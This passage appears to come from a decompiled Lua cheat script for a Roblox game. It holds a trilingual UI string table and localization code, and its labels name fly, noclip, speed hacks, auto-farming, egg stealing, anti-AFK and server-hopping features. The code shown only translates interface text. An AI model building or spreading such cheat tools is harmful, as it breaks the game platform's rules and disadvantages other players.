	["Không bao giờ bán"] = { "Never sell", "Jangan pernah jual" },
	["Giữ N thú tốt"] = { "Keep N best pets", "Simpan N pet terbaik" },
	["Giữ các loài"] = { "Protected species", "Spesies dilindungi" },
	["Giữ đồ đột biến"] = { "Keep mutated items", "Simpan item mutasi" },
	["Giữ trứng hào quang"] = { "Keep aura eggs", "Simpan telur aura" },
	["Giữ đồ Halloween"] = { "Keep Halloween items", "Simpan item Halloween" },
	["Giữ từ tiền/s"] = { "Keep above money/s", "Simpan di atas uang/detik" },
	["Nâng cấp"] = { "Upgrades", "Peningkatan" },
	["Giữ lại tiền"] = { "Money reserve", "Cadangan uang" },
	["Nhận tiền offline"] = { "Claim offline earnings", "Ambil pendapatan offline" },
	["Tự nâng nhà"] = { "Auto upgrade plot", "Otomatis tingkatkan lahan" },
	["Tự nâng máy chạy"] = { "Auto upgrade treadmill", "Otomatis tingkatkan treadmill" },
	["Máy chạy tới cấp"] = { "Target treadmill level", "Target level treadmill" },
	["Mua vệt tốt nhất"] = { "Buy best trail", "Beli trail terbaik" },
	["Phần thưởng"] = { "Rewards", "Hadiah" },
	["Thưởng sổ thú"] = { "Pet index rewards", "Hadiah indeks pet" },
	["Thưởng trứng giới hạn"] = { "Limited egg rewards", "Hadiah telur terbatas" },
	["Quà nhóm"] = { "Group rewards", "Hadiah grup" },
	["Mốc Boss Mastery"] = { "Boss Mastery milestones", "Pencapaian Boss Mastery" },
	["Tự mua shop boss"] = { "Auto buy boss shop", "Otomatis beli di toko boss" },
	["Món cần mua"] = { "Items to buy", "Item untuk dibeli" },
	["Đang tải"] = { "Loading", "Memuat" },
	["Trạng thái"] = { "Status", "Status" },
	["Đang chờ"] = { "Waiting", "Menunggu" },
	["Đang diễn ra"] = { "In progress", "Sedang berlangsung" },
	["Tự làm sự kiện"] = { "Auto events", "Event otomatis" },
	["Đua"] = { "Race", "Balapan" },
	["Tự đua"] = { "Auto race", "Balapan otomatis" },
	["Tốc độ đua"] = { "Race speed", "Kecepatan balapan" },
	["Tự dùng vật phẩm"] = { "Auto use items", "Otomatis gunakan item" },
	["Né bẫy"] = { "Avoid traps", "Hindari jebakan" },
	["Nhận mốc thắng"] = { "Claim win milestones", "Ambil hadiah kemenangan" },
	["Đua The Hollow"] = { "The Hollow race", "Balapan The Hollow" },
	["Đèn xanh đèn đỏ"] = { "Red Light Green Light", "Lampu Merah Lampu Hijau" },
	["Đứng yên đèn đỏ"] = { "Stop on red light", "Berhenti saat lampu merah" },
	["Lấy trứng đèn đỏ"] = { "Collect red light eggs", "Ambil telur lampu merah" },
	["Sao băng"] = { "Shooting stars", "Bintang jatuh" },
	["Tự bắt sao băng"] = { "Auto catch stars", "Otomatis tangkap bintang" },
	["Trứng admin"] = { "Admin egg", "Telur admin" },
	["Tự giành trứng"] = { "Auto capture egg", "Otomatis rebut telur" },
	["Tốc độ lao tới"] = { "Approach speed", "Kecepatan mendekat" },
	["Khu chạy vòng"] = { "Circling zone", "Zona berputar" },
	["Trứng T-Rex"] = { "T-Rex egg", "Telur T-Rex" },
	["Sự kiện quái vật"] = { "Monster event", "Event monster" },
	["Tự nhận cúp sự kiện quái vật"] = {
		"Auto claim monster event trophies",
		"Otomatis ambil trofi event monster",
	},
	["Tự đánh boss"] = { "Auto fight boss", "Otomatis lawan boss" },
	["Không dính chiêu"] = { "Avoid boss abilities", "Hindari kemampuan boss" },
	["Phòng lab"] = { "Lab", "Lab" },
	["Tự đổi lab"] = { "Auto lab exchange", "Pertukaran lab otomatis" },
	["Tự đổi công thức"] = { "Auto reroll recipe", "Otomatis ganti resep" },
	["Lấy trứng cho lab"] = { "Collect lab eggs", "Ambil telur untuk lab" },
	["Bướm"] = { "Butterflies", "Kupu-kupu" },
	["Tự bắt bướm"] = { "Auto catch butterflies", "Otomatis tangkap kupu-kupu" },
	["Loại bướm"] = { "Butterfly types", "Jenis kupu-kupu" },
	["Tự nâng cấp bướm"] = { "Auto butterfly upgrades", "Otomatis tingkatkan kupu-kupu" },
	["Tự chế tinh chất"] = { "Auto craft essence", "Otomatis buat esensi" },
	["Hoa anh đào"] = { "Cherry blossom", "Bunga sakura" },
	["Tự đánh cây hoa"] = { "Auto hit blossom tree", "Otomatis pukul pohon sakura" },
	["Tự dùng lò ấp"] = { "Auto use incubator", "Otomatis gunakan inkubator" },
	["Nạp đầy lò"] = { "Fill incubator", "Isi inkubator" },
	["Wisp & Cây phép"] = { "Wisp & Magic Tree", "Wisp & Pohon Ajaib" },
	["Nhiệm vụ Wisp"] = { "Wisp quests", "Misi Wisp" },
	["Mở Cây phép"] = { "Unlock Magic Tree", "Buka Pohon Ajaib" },
	["Tự bắn"] = { "Auto shoot", "Tembak otomatis" },
	["Tự cầm súng"] = { "Auto equip gun", "Otomatis pakai senjata" },
	["Chưa kiểm chứng"] = { "Unverified", "Belum diverifikasi" },
	["Ánh sáng vs Bóng tối"] = { "Light vs Darkness", "Cahaya vs Kegelapan" },
	["Chưa test"] = { "Untested", "Belum diuji" },
	["Cây đậu thần"] = { "Beanstalk", "Pohon kacang ajaib" },
	["Farm hết Halloween"] = { "Farm all Halloween activities", "Farm semua aktivitas Halloween" },
	["Vào chiều không gian"] = { "Enter dimension", "Masuk dimensi" },
	["Vào"] = { "Enter", "Masuk" },
	["Rời chiều không gian"] = { "Leave dimension", "Keluar dimensi" },
	["Rời"] = { "Leave", "Keluar" },
	["Ẩn màn chuyển cảnh"] = { "Hide transitions", "Sembunyikan transisi" },
	["Trứng"] = { "Eggs", "Telur" },
	["Tự lấy trứng"] = { "Auto collect eggs", "Otomatis ambil telur" },
	["Vùng xa nhất"] = { "Farthest zone", "Zona terjauh" },
	["Ưu tiên Royal Mimic"] = { "Prioritize Royal Mimic", "Utamakan Royal Mimic" },
	["Mang trứng về nhanh"] = { "Fast egg delivery", "Antar telur cepat" },
	["Độ nhanh"] = { "Speed level", "Tingkat kecepatan" },
	["Độ an toàn"] = { "Safety level", "Tingkat keamanan" },
	["Tốc độ chạy"] = { "Run speed", "Kecepatan lari" },
	["Chờ sẵn đợt trứng"] = { "Wait for egg waves", "Tunggu gelombang telur" },
	["Tự mua trứng"] = { "Auto buy eggs", "Otomatis beli telur" },
	["Giới hạn mua trứng"] = { "Egg purchase limit", "Batas pembelian telur" },
	["Quái & câu cá"] = { "Monsters & Fishing", "Monster & Memancing" },
	["Tự đánh quái"] = { "Auto fight monsters", "Otomatis lawan monster" },
	["Cướp mạng"] = { "Finish weak monsters", "Habisi monster lemah" },
	["Tự câu cá"] = { "Auto fish", "Memancing otomatis" },
	["Chỗ câu"] = { "Fishing location", "Lokasi memancing" },
	["Tự chọn"] = { "Automatic", "Otomatis" },
	["Ao chiều Halloween"] = { "Halloween dimension pond", "Kolam dimensi Halloween" },
	["Hang cống"] = { "Sewer cave", "Gua selokan" },
	["Ao ngoài map"] = { "Main map pond", "Kolam peta utama" },
	["Bí Ngô & Ghouler"] = { "Pumpkin & Ghouler", "Labu & Ghouler" },
	["Trăng Bí Ngô"] = { "Pumpkin Moon", "Bulan Labu" },
	["Bí Ngô Vương"] = { "Pumpkin King", "Raja Labu" },
	["Chống đòn boss"] = { "Avoid boss attacks", "Hindari serangan boss" },
	["Nhận thưởng thông thạo"] = { "Claim mastery rewards", "Ambil hadiah mastery" },
	["Nhiệm vụ"] = { "Quests", "Misi" },
	["Nhiệm vụ Chó Ma"] = { "Ghost Dog quests", "Misi Anjing Hantu" },
	["Chìa khóa dinh thự"] = { "Mansion key", "Kunci mansion" },
	["Tàu Ma"] = { "Ghost Train", "Kereta Hantu" },
	["Tự đi Tàu Ma"] = { "Auto Ghost Train", "Kereta Hantu otomatis" },
	["Đổi linh hồn"] = { "Exchange souls", "Tukar jiwa" },
	["Tự về nhà"] = { "Auto return home", "Otomatis pulang" },
	["Số trứng hiển thị"] = { "Egg display limit", "Batas tampilan telur" },
	["Người chơi"] = { "Players", "Pemain" },
	["Bảo vệ"] = { "Guards", "Penjaga" },
	["Bẫy"] = { "Traps", "Jebakan" },
	["Trứng Halloween"] = { "Halloween eggs", "Telur Halloween" },
	["Hiệu năng"] = { "Performance", "Performa" },
	["Hiện FPS / ping"] = { "Show FPS / ping", "Tampilkan FPS / ping" },
	["Giới hạn FPS"] = { "Limit FPS", "Batasi FPS" },
	["FPS tối đa"] = { "Maximum FPS", "FPS maksimum" },
	["Giảm lag"] = { "Reduce lag", "Kurangi lag" },
	["Ẩn thú và trứng"] = { "Hide pets and eggs", "Sembunyikan pet dan telur" },
	["Ẩn người chơi khác"] = { "Hide other players", "Sembunyikan pemain lain" },
	["Tắt hiển thị 3D"] = { "Disable 3D rendering", "Matikan tampilan 3D" },
	["Di chuyển"] = { "Movement", "Pergerakan" },
	Bay = { "Fly", "Terbang" },
	["Tốc độ bay"] = { "Fly speed", "Kecepatan terbang" },
	["Xuyên tường"] = { "Noclip", "Tembus dinding" },
	["Tốc độ"] = { "Speed", "Kecepatan" },
	["Lực nhảy"] = { "Jump power", "Kekuatan lompat" },
	["Độ cao nhảy"] = { "Jump height", "Tinggi lompat" },
	["Nhảy vô hạn"] = { "Infinite jump", "Lompat tanpa batas" },
	["Chống ngã"] = { "Anti ragdoll", "Anti jatuh" },
	["Né gậy"] = { "Avoid bats", "Hindari pemukul" },
	["Tự đánh gậy"] = { "Auto swing bat", "Otomatis ayunkan pemukul" },
	["Chống AFK"] = { "Anti AFK", "Anti AFK" },
	["Dịch chuyển"] = { "Teleport", "Teleportasi" },
	["Về nhà"] = { "Go home", "Pulang" },
	["Tới máy chạy"] = { "Go to treadmill", "Ke treadmill" },
	["Tới vạch kẻ"] = { "Go to boundary", "Ke garis batas" },
	["Đi"] = { "Go", "Pergi" },
	["Máy chủ"] = { "Server", "Server" },
	["Server hiện tại"] = { "Current server", "Server saat ini" },
	["Đổi server"] = { "Switch server", "Ganti server" },
	["Server ít người"] = { "Low population server", "Server sepi" },
	["Server ping thấp"] = { "Low ping server", "Server ping rendah" },
	["Đổi"] = { "Switch", "Ganti" },
	["Vào lại server"] = { "Rejoin server", "Masuk ulang server" },
	["Sao chép JobId"] = { "Copy JobId", "Salin JobId" },
	["Chép"] = { "Copy", "Salin" },
	["dán JobId"] = { "paste JobId", "tempel JobId" },
	["Vào theo JobId"] = { "Join by JobId", "Masuk melalui JobId" },
	["Tự vào lại"] = { "Auto rejoin", "Otomatis masuk ulang" },
	["Tự chạy lại hub"] = { "Auto reload hub", "Otomatis muat ulang hub" },
	["Link webhook"] = { "Webhook URL", "URL webhook" },
	["Bật webhook"] = { "Enable webhook", "Aktifkan webhook" },
	["Báo giao từ"] = { "Minimum delivery alert rarity", "Kelangkaan minimum notifikasi pengantaran" },
	["Báo trứng hiếm"] = { "Rare egg alerts", "Notifikasi telur langka" },
	["Độ hiếm tối thiểu"] = { "Minimum rarity", "Kelangkaan minimum" },
	["Tổng kết định kỳ"] = { "Periodic summary", "Ringkasan berkala" },
	["Mỗi (phút)"] = { "Interval (minutes)", "Interval (menit)" },
	["Gửi thử"] = { "Send test", "Kirim uji coba" },
	["Gửi"] = { "Send", "Kirim" },
	["Giao diện"] = { "Interface", "Antarmuka" },
	["Chủ đề"] = { "Theme", "Tema" },
	["Vị trí tab"] = { "Tab position", "Posisi tab" },
	["Phím ẩn/hiện"] = { "Toggle key", "Tombol tampil/sembunyi" },
	["Cấu hình"] = { "Configuration", "Konfigurasi" },
	["Nhật ký console"] = { "Console log", "Log konsol" },
	["Lưu cấu hình"] = { "Save configuration", "Simpan konfigurasi" },
	["Đã lưu"] = { "Saved", "Disimpan" },
	["Lưu"] = { "Save", "Simpan" },
	["Về mặc định"] = { "Restore defaults", "Pulihkan bawaan" },
	["Đã đặt lại"] = { "Reset complete", "Reset selesai" },
	["Đặt lại"] = { "Reset", "Reset" },
	["Tắt hub"] = { "Unload hub", "Tutup hub" },
	["Tắt"] = { "Off", "Mati" },
	["Chạy"] = { "Run", "Jalankan" },
	["Tất cả"] = { "All", "Semua" },
}

tbl25.Locale.Text = function(arg)
	local automatic

	if tbl.Language == "Auto" then
		automatic = tbl25.Locale.Automatic or tbl.Language
	else
		automatic = tbl.Language
	end

	local v = table.find(tbl25.Locale.Languages, automatic)
	local v2 = tbl25.Locale.Words[arg]

	if not v then
		return arg
	end

	local v3 = v
	local v4 = v2
	local v5 = v3
	if v5 == 1 then
		return arg
	end

	if v4 then
		return v4[v5 - 1]
	end
	return tbl25.Locale.Compose(arg, v5 - 1)
end

tbl25.Locale.Escape = function(arg)
	return (arg:gsub("([%%%^%$%(%)%.%[%]%*%+%-%?])", "%%%1"))
end

tbl25.Locale.Prepare = function()
	tbl25.Locale.Templates = {}
	tbl25.Locale.Fragments = {}
	tbl25.Locale.Buckets = {}
	local v, v2, v3 = pairs(tbl25.Locale.Words)

	for k, v6 in v, v2, v3 do
		local tbl41 = {}

		local n3 = 1

		local n4 = 0

		while n3 <= #k do
			local pos, v14 = k:find("%%[-+ #0]*%d*%.?%d*[cdiouxXeEfgGqs%%]", n3)

			if pos then
				local v15 = n3

				local v19 = v14
				local v20 = pos

				table.insert(tbl41, tbl25.Locale.Escape(k:sub(v15, v20 - 1)))
				local str = k:sub(v20, v19)
				local v25, v26, v27, v28, v29, v30

				if str == "%%" then
					table.insert(tbl41, "%%")
					local v31 = v19
					v25 = n4
					v26 = v31
				else
					local n5 = n4 + 1
					local insert = table.insert
					local flag = str:sub(-1) == "s"
					local v35, v36, str2, v37, v38, v39, v40

					if flag then
						v35 = n5
						v36 = insert

						str2 = "(.-)"
					else
						v35 = n5
						v36 = insert
						str2 = flag
					end

					if not str2 then
						str2 = "([%+%-%.%d]+)"
					end

					v36(tbl41, str2)
					local v41 = v19
					v25 = v35
					v26 = v41
				end

				local v31 = v25
				n3 = v26 + 1

				n4 = v31
				continue
			end

			break
		end

		local flag = n4 > 0
		local flag2, v14, v15, v16, v17

		if flag then
			local flag3 = k ~= v6[1]

			if flag3 then
				flag2 = flag3
			else
				flag2 = k ~= v6[2]
			end
		else
			flag2 = flag
		end

		if flag2 then
			table.insert(tbl41, tbl25.Locale.Escape(k:sub(n3)))
			table.insert(tbl25.Locale.Templates, { Pattern = "^" .. table.concat(tbl41) .. "$", Words = v6, Size = #k })
		else
			local flag3 = n4 == 0
			local flag4, v22, v23, v24, v25

			if flag3 then
				flag4 = k ~= ""
			else
				flag4 = flag3
			end

			if flag4 then
				local flag5 = k ~= v6[1]

				if flag5 then
					flag4 = flag5
				else
					flag4 = k ~= v6[2]
				end
			end

			if flag4 then
				table.insert(tbl25.Locale.Fragments, { Source = k, Words = v6 })
			end
		end
	end

	table.sort(tbl25.Locale.Templates, function(arg, arg2)
		return arg.Size > arg2.Size
	end)

	table.sort(tbl25.Locale.Fragments, function(arg, arg2)
		return #arg.Source > #arg2.Source
	end)

	local v6, v7, v8 = ipairs(tbl25.Locale.Fragments)

	for _, v11 in v6, v7, v8 do
		local str = v11.Source:sub(1, 1)
		local buckets = tbl25.Locale.Buckets
		local v12 = tbl25.Locale.Buckets[str]
		local v13, v14, tbl41, v15, v16, v17, v18

		if v12 then
			v13 = str
			v14 = buckets
			tbl41 = v12
		else
			v13 = str
			v14 = buckets

			tbl41 = {}
		end

		v14[v13] = tbl41
		table.insert(tbl25.Locale.Buckets[v13], v11)
	end
end

tbl25.Locale.Compose = function(arg, arg2)
	local v = ipairs
	local templates = tbl25.Locale.Templates or {}

	for _, template in v(templates) do
		local tbl41 = { arg:match(template.Pattern) }

		if #tbl41 > 0 then
			local n = 0

			return (
				template.Words[arg2]:gsub("%%[-+ #0]*%d*%.?%d*[cdiouxXeEfgGqs%%]", function(arg3)
					if arg3 == "%%" then
						return "%"
					end
					n += 1
					local v2 = tbl41[n]
					local v3 = tbl25.Locale.Words[v2]

					if v3 then
						v2 = v3[arg2] or v2
					end

					return v2
				end)
			)
		end
	end

	if arg:find("\n", 1, true) then
		return (
			arg:gsub("[^\n]+", function(arg3)
				local v2 = tbl25.Locale.Words[arg3]
				local v3

				if v2 then
					v3 = v2[arg2] or tbl25.Locale.Compose(arg3, arg2)
				else
					v3 = tbl25.Locale.Compose(arg3, arg2)
					return v3
				end

				return v3
			end)
		)
	end

	local tbl41 = {}
	local n = 1
	local v2

	while n <= #arg do
		local v3, v4, v5 = ipairs(tbl25.Locale.Buckets and tbl25.Locale.Buckets[arg:sub(n, n)] or {})

		local exitTo = nil

		for _, _iter_s6 in v3, v4, v5 do
			v2 = _iter_s6
			local source = v2.Source

			if arg:sub(n, n + #v2.Source - 1) == source then
				local str = arg:sub(n - 1, n - 1)
				local str2 = arg:sub(n + #v2.Source, n + #v2.Source)
				local str3 = v2.Source:sub(1, 1)
				local str4 = v2.Source:sub(-1)
				local match = str:match("[%w\128-\255]")
				local v8, v9, match2, v10, v11, v12, v13

				if match then
					v8 = str2
					v9 = str4
					match2 = str3:match("[%w\128-\255]")
				else
					v8 = str2
					v9 = str4
					match2 = match
				end

				local flag = not match2
				local flag2, v14, v15, v16, v17

				if match2 then
					flag2 = flag
				else
					local v18 = v8
					local v19 = v9

					local match3 = v18:match("[%w\128-\255]")
					local match4

					if match3 then
						match4 = v19:match("[%w\128-\255]")
					else
						match4 = match3
					end

					flag2 = not match4
				end

				if flag2 then
					exitTo = 1
					break
				end
			end
		end

		if exitTo == 1 then
			table.insert(tbl41, v2.Words[arg2])
			n += #v2.Source
		else
			table.insert(tbl41, arg:sub(n, n))
			n += 1
		end
	end

	return table.concat(tbl41)
end

tbl25.Locale.Detect = function(arg)
	local match = string.lower(tostring(arg)):match("^%a+")
	if match == "vi" then
		return "Tiếng Việt"
	end

	if match == "id" then
		return "Bahasa Indonesia"
	end
	return "English"
end

tbl25.Locale.Paint = function(arg, arg2)
	local v = tbl25.Locale.Text(arg2.Source)
	arg2.Rendered = v

	if arg[arg2.Property] ~= v then
		arg[arg2.Property] = v
	end
end

tbl25.Locale.Watch = function(arg)
	if tbl25.Locale.Nodes[arg] then
		return
	end

	if not arg:IsA("TextLabel") and not arg:IsA("TextButton") and not arg:IsA("TextBox") then
		return
	end

	local str

	if arg:IsA("TextBox") then
		str = "PlaceholderText"
	else
		str = "Text"
	end

	local tbl41 = { Property = str, Source = arg[str] }
	tbl25.Locale.Nodes[arg] = tbl41

	tbl41.Changed = arg:GetPropertyChangedSignal(str):Connect(function()
		if arg[str] == tbl41.Rendered then
			return
		end
		tbl41.Source = arg[str]
		tbl25.Locale.Paint(arg, tbl41)
	end)

	tbl41.Destroying = arg.Destroying:Connect(function()
		tbl41.Changed:Disconnect()
		tbl41.Destroying:Disconnect()
		tbl25.Locale.Nodes[arg] = nil
	end)

	tbl25.Locale.Paint(arg, tbl41)
end

tbl25.Locale.Apply = function(arg)
	local v = tbl
	local language

	if table.find(tbl25.Locale.Options, arg) then
		language = arg or "Auto"
	else
		language = "Auto"
	end

	v.Language = language
	local v2, v3, v4 = pairs(tbl25.Locale.Nodes)
	local v5 = __geniter_packed(v2, v3, v4)

	while true do
		local v6 = table.pack(v5())

		if v6[1] then
			tbl25.Locale.Paint((v6[2])[1], (v6[2])[2])
		else
			break
		end
	end
end

tbl25.Locale.Start = function(arg)
	local ok, result = pcall(function()
		local LocalizationService = game:GetService("LocalizationService")
		local systemLocaleId

		if LocalizationService.RobloxLocaleId == "" then
			systemLocaleId = LocalizationService.SystemLocaleId
		else
			local robloxLocaleId = LocalizationService.RobloxLocaleId

			if robloxLocaleId then
				systemLocaleId = robloxLocaleId
			else
				systemLocaleId = LocalizationService.SystemLocaleId
				return systemLocaleId
			end
		end

		return systemLocaleId
	end)

	local locale = tbl25.Locale
	local detect = tbl25.Locale.Detect
	local v, v2, str

	if ok then
		local v3 = result
		v = locale
		v2 = detect
		str = v3 or "en-us"
	else
		v = locale
		v2 = detect
		str = "en-us"
	end

	v.Automatic = v2(str)
	tbl2.Connect(arg.DescendantAdded, tbl25.Locale.Watch)
	local v3, v4, v5 = ipairs(arg:GetDescendants())
	local v6 = __geniter_packed(v3, v4, v5)

	while true do
		local v7 = table.pack(v6())

		if v7[1] then
			tbl25.Locale.Watch((v7[2])[2])
		else
			break
		end
	end
end

tbl25.Locale.Stop = function()
	local v, v2, v3 = pairs(tbl25.Locale.Nodes)
	local v4 = __geniter_packed(v, v2, v3)

	while true do
		local v5 = table.pack(v4())

		if not v5[1] then
			break
		end

		local v6 = (v5[2])[1]
		local v7 = (v5[2])[2]
		v7.Changed:Disconnect()
		v7.Destroying:Disconnect()
		v6[v7.Property] = v7.Source
	end

	table.clear(tbl25.Locale.Nodes)
end

tbl25.Locale.Extra = {
	["Đang rảnh"] = { "Idle", "Menganggur" },
	[" · "] = { " · ", " · " },
	["Không trả lại được humanoid gốc"] = {
		"Could not restore original character",
		"Tidak dapat memulihkan karakter",
	},
	["Hang cống chỉ vào được từ thị trấn Tàu Ma"] = {
		"Enter the sewer cave from Ghost Train town",
		"Masuk gua selokan dari kota Kereta Hantu",
	},
	["Không thấy xoáy nước vào hang cống"] = {
		"Sewer entrance whirlpool not found",
		"Pusaran masuk selokan tidak ditemukan",
	},
	["Đang xuống hang cống"] = { "Entering sewer cave", "Memasuki gua selokan" },
	["Xuống hang cống hụt"] = { "Could not enter sewer cave", "Gagal memasuki gua selokan" },
	["Không thấy lối lên khỏi hang cống"] = { "Sewer exit not found", "Jalan keluar selokan tidak ditemukan" },
	["Đang lên khỏi hang cống"] = { "Leaving sewer cave", "Keluar dari gua selokan" },
	["Đang rời thị trấn Tàu Ma về nhà"] = {
		"Returning home from Ghost Train town",
		"Pulang dari kota Kereta Hantu",
	},
	["Chưa rời được thị trấn, thử lại sau"] = {
		"Could not leave town; retrying later",
		"Belum bisa keluar kota; coba lagi nanti",
	},
	["map chính"] = { "main map", "peta utama" },
	["chiều Halloween"] = { "Halloween dimension", "dimensi Halloween" },
	["hang cống"] = { "sewer cave", "gua selokan" },
	["thị trấn Tàu Ma"] = { "Ghost Train town", "kota Kereta Hantu" },
	["Không có đường từ "] = { "No route from ", "Tidak ada rute dari " },
	["Trứng đã bị lấy, đổi mục tiêu"] = { "Egg taken; changing target", "Telur diambil; ganti target" },
	["Trứng đã đổi chỗ, tìm lại"] = { "Egg moved; searching again", "Telur berpindah; mencari lagi" },
	["Trứng không còn hợp lọc, đổi mục tiêu"] = {
		"Egg no longer matches filters; changing target",
		"Telur tidak cocok filter; ganti target",
	},
	["Túi trứng đầy"] = { "Egg bag full", "Tas telur penuh" },
	[" · bỏ qua 10 phút"] = { " · skipped for 10 minutes", " · dilewati selama 10 menit" },
	["Lỗi: "] = { "Error: ", "Kesalahan: " },
	["trứng đã mất"] = { "egg lost", "telur hilang" },
	["Bị hạ gục, chờ %.1fs"] = { "Knocked down; waiting %.1fs", "Terjatuh; tunggu %.1fdtk" },
	["Đang bước qua vạch"] = { "Crossing the boundary", "Melewati garis batas" },
	["Qua vạch hụt: %s sau %.1fs, tốc độ %d, %s vạch %.0f st, %s"] = {
		"Crossing failed: %s after %.1fs, speed %d, %s boundary %.0f st, %s",
		"Gagal melewati: %s setelah %.1fdtk, kecepatan %d, %s batas %.0f st, %s",
	},
	["đã qua"] = { "crossed", "sudah melewati" },
	["còn cách"] = { "remaining distance", "jarak tersisa" },
	["còn cầm"] = { "still carrying", "masih membawa" },
	["mất trứng"] = { "egg lost", "telur hilang" },
	["Đang đi bộ qua vạch"] = { "Walking across the boundary", "Berjalan melewati batas" },
	["Đang nhặt lại trứng ở vạch"] = { "Recovering egg at boundary", "Mengambil kembali telur di batas" },
	["Không thả được trứng ở vạch, vẫn thử giao"] = {
		"Could not drop egg at boundary; trying delivery",
		"Gagal meletakkan telur di batas; mencoba mengantar",
	},
	["Trứng rơi ở vạch, đang nhặt lại"] = {
		"Egg dropped at boundary; recovering",
		"Telur jatuh di batas; mengambil kembali",
	},
	["Trứng rơi, đang nhặt lại"] = { "Egg dropped; recovering", "Telur jatuh; mengambil kembali" },
	["Đang mang trứng về"] = { "Bringing egg home", "Membawa telur pulang" },
	["Đang mang trứng về · X %d"] = { "Bringing egg home · X %d", "Membawa telur pulang · X %d" },
	["Lính canh lấy lại trứng, bỏ qua"] = {
		"Guard recovered egg; skipping",
		"Penjaga mengambil telur; dilewati",
	},
	["Trứng tuột, đang nhặt lại"] = { "Egg slipped; recovering", "Telur terlepas; mengambil kembali" },
	["bị lính bắt"] = { "caught by guard", "tertangkap penjaga" },
	["giao thất bại, trứng về tổ"] = {
		"delivery failed; egg returned to nest",
		"gagal mengantar; telur kembali ke sarang",
	},
	["bị đánh rơi trứng"] = { "egg knocked loose", "telur terjatuh akibat pukulan" },
	["nhân vật chết"] = { "character died", "karakter mati" },
	["mất trứng trên đường về"] = { "egg lost on return trip", "telur hilang saat pulang" },
	["Đã giao "] = { "Delivered ", "Berhasil mengantar " },
	["Chưa giao được "] = { "Could not deliver ", "Belum berhasil mengantar " },
	[", thử lại"] = { "; retrying", "; mencoba lagi" },
	["không tới được trứng"] = { "could not reach egg", "tidak dapat mencapai telur" },
	["nhân vật chết trên đường"] = { "character died on the way", "karakter mati di perjalanan" },
	["Người khác sắp lấy "] = { "Another player is about to take ", "Pemain lain akan mengambil " },
	[", đổi mục tiêu"] = { "; changing target", "; ganti target" },
	["Không xuống được máy chạy"] = { "Could not leave treadmill", "Tidak dapat turun dari treadmill" },
	["Đang tới %s · %s · %s/s"] = { "Heading to %s · %s · %s/s", "Menuju %s · %s · %s/dtk" },
	["Đang nhặt "] = { "Picking up ", "Mengambil " },
	["không nhặt được"] = { "could not pick up", "gagal mengambil" },
	["Chưa biết tổ trứng để chờ"] = { "Egg nest location unknown", "Lokasi sarang telur belum diketahui" },
	["Đang tới chờ trứng ở "] = { "Going to wait for eggs at ", "Menuju tempat menunggu telur di " },
	["Đang chờ trứng mới ở "] = { "Waiting for new eggs at ", "Menunggu telur baru di " },
	[" · %ds"] = { " · %ds", " · %ddtk" },
	["Đuổi %s · %s %s/s"] = { "Chasing %s · %s %s/s", "Mengejar %s · %s %s/dtk" },
	[" chạy thoát"] = { " escaped", " berhasil kabur" },
	["Đánh trúng "] = { "Hit ", "Berhasil memukul " },
	[", nhặt "] = { "; picking up ", "; mengambil " },
	["Đánh hụt "] = { "Missed ", "Gagal memukul " },
	["trứng"] = { "eggs", "telur" },
	["Đang tắt"] = { "Disabled", "Nonaktif" },
	["Đang đọc trứng trên bản đồ"] = { "Scanning eggs on map", "Memindai telur di peta" },
	["Túi trứng đầy (%d/%d)"] = { "Egg bag full (%d/%d)", "Tas telur penuh (%d/%d)" },
	["Bị hạ gục, chờ đứng dậy"] = { "Knocked down; waiting to stand", "Terjatuh; menunggu berdiri" },
	["Đang chạy máy chạy, chờ trứng hợp lọc"] = {
		"Using treadmill while waiting for matching eggs",
		"Menggunakan treadmill sambil menunggu telur cocok",
	},
	["Không có trứng hợp lọc · %d trứng đang tạm bỏ qua"] = {
		"No matching eggs · %d temporarily skipped",
		"Tidak ada telur cocok · %d dilewati sementara",
	},
	["Chưa có trứng nào trên bản đồ"] = { "No eggs on the map yet", "Belum ada telur di peta" },
	["Không có trứng hợp lọc"] = { "No matching eggs", "Tidak ada telur cocok" },
	["Không trứng nào đạt %s/s (cao nhất %s/s), hạ mức lọc nếu muốn cướp"] = {
		"No eggs reach %s/s (highest %s/s); lower the filter to steal",
		"Tidak ada telur mencapai %s/dtk (tertinggi %s/dtk); turunkan filter untuk mencuri",
	},
	[" [ưu tiên]"] = { " [priority]", " [prioritas]" },
	[" [mới]"] = { " [new]", " [baru]" },
	["%d. %s · %s · %s · %s/s · %d st%s"] = {
		"%d. %s · %s · %s · %s/s · %d st%s",
		"%d. %s · %s · %s · %s/dtk · %d st%s",
	},
	["Trứng tốt nhất · %d/%d hợp lọc"] = {
		"Best egg · %d/%d match filters",
		"Telur terbaik · %d/%d cocok filter",
	},
	["Không có trứng hợp lọc trên bản đồ"] = {
		"No matching eggs on map",
		"Tidak ada telur cocok di peta",
	},
	["Đã giao %d · Mất %d\n%.1f trứng/giờ · +%s/s mỗi giờ\nTúi trứng %d/%d"] = {
		[[Delivered %d · Lost %d
%.1f eggs/hour · +%s/s per hour
Egg bag %d/%d]],
		[[Diantar %d · Hilang %d
%.1f telur/jam · +%s/dtk per jam
Tas telur %d/%d]],
	},
	["không phản hồi"] = { "no response", "tidak ada respons" },
	["Máy chạy lỗi chỗ đứng, đang hồi sinh"] = {
		"Treadmill position error; respawning",
		"Posisi treadmill bermasalah; respawn",
	},
	["Không thấy máy chạy của bạn"] = { "Your treadmill was not found", "Treadmill kamu tidak ditemukan" },
	["Đang tới máy chạy"] = { "Heading to treadmill", "Menuju treadmill" },
	["Không tới được máy chạy"] = { "Could not reach treadmill", "Tidak dapat mencapai treadmill" },
	["Đang chạy máy chạy"] = { "Running on treadmill", "Berlari di treadmill" },
	["Máy chạy từ chối: "] = { "Treadmill rejected: ", "Treadmill menolak: " },
	["Cướp trứng: "] = { "Steal eggs: ", "Curi telur: " },
	["Đã mặc thú tốt nhất ("] = { "Equipped best pets (", "Memakai pet terbaik (" },
	[" thú)"] = { " pets)", " pet)" },
	["Chưa mặc được: "] = { "Could not equip: ", "Belum bisa memakai: " },
	["Đã thích "] = { "Favorited ", "Memfavoritkan " },
	[" thú"] = { " pets", " pet" },
	["Chưa nhận được trứng ghép: "] = {
		"Could not claim fused egg: ",
		"Belum bisa mengambil telur gabungan: ",
	},
	["Máy đang ghép"] = { "Fusion in progress", "Penggabungan berlangsung" },
	["Đang nhận trứng ghép"] = { "Claiming fused egg", "Mengambil telur gabungan" },
	["Chưa có 3 thú cùng loài tới "] = {
		"Need 3 pets of the same species up to ",
		"Butuh 3 pet spesies sama hingga ",
	},
